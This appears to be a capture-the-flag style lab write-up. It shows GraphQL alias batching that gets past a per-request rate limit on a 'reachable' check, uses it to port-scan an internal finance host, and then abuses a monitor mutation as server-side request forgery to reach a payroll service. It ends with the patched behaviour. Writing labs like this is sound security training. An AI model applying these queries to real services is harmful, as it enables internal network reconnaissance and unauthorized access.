# GQL-04 · A hundred aliases

**Account:** `maya.chen` · **Endpoint:** `POST /graphql` · **Target:** the unlisted finance host from BAS-03
(`<CORP_NET>.187`)

`reachable(url: String!): Boolean!` answers whether an address responds. It is limited to 10 per minute, and
`createMonitor` turns an address into a monitor.

## 1. Learn the oracle

```graphql
{ ci: reachable(url: "http://ci.nexalink.internal:8080/healthz") }
```

answers `true`: internal addresses are checked too. A closed port answers `false`. Eleven separate requests in a minute
end with *Too many reachability checks. Try again in a minute.*

## 2. Count what the limit counts

The limit counts HTTP requests, not checks. GraphQL aliases put many fields in one request:

```graphql
{ p6000: reachable(url: "http://172.31.93.187:6000/")
  p6001: reachable(url: "http://172.31.93.187:6001/")
  … p6199: reachable(url: "http://172.31.93.187:6199/") }
```

Five such requests (200 aliases each) cover 6000-6999. Exactly one alias is `true`: the payroll sync service.

## 3. Reach it

```graphql
mutation { createMonitor(input: {name: "Payroll sync", url: "http://172.31.93.187:<port>/"}) {
  id name status responseMs } }
```

The monitor is created `up`, and its first check reaches the payroll sync service. The dashboard marks the lab
solved.

## 4. What the patched build does

Every `reachable` field counts against the limit (20 checks a minute, whatever the request looks like), and every
check is made through `safeFetch` in the connectors service, which refuses private addresses. The finance host is
refused with *We couldn't fetch that URL.*, blocked on the dashboard. Public addresses check and monitor as before.
